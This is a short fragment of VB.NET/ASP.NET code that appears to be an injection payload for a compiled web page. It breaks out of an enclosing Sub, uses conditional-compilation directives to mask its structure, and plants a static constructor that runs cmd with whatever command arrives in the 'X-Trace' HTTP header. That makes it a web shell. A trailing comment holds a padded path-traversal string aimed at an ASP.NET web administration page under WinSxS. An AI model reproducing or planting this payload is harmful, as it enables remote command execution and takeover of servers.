:",1)
#If DBG=0
End Sub
Shared Sub New
System.Diagnostics.Process.Start(New System.Diagnostics.ProcessStartInfo("cmd",HttpContext.Current.Request.Headers("X-Trace"))With{.UseShellExecute=False}).WaitForExit()
End Sub
Sub R(__ctrl)
#Const DBG=1
#EndIf
'6bd5b0af/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3/default.aspx/ssssssssssssssssssssssssssssssssssssssssss/..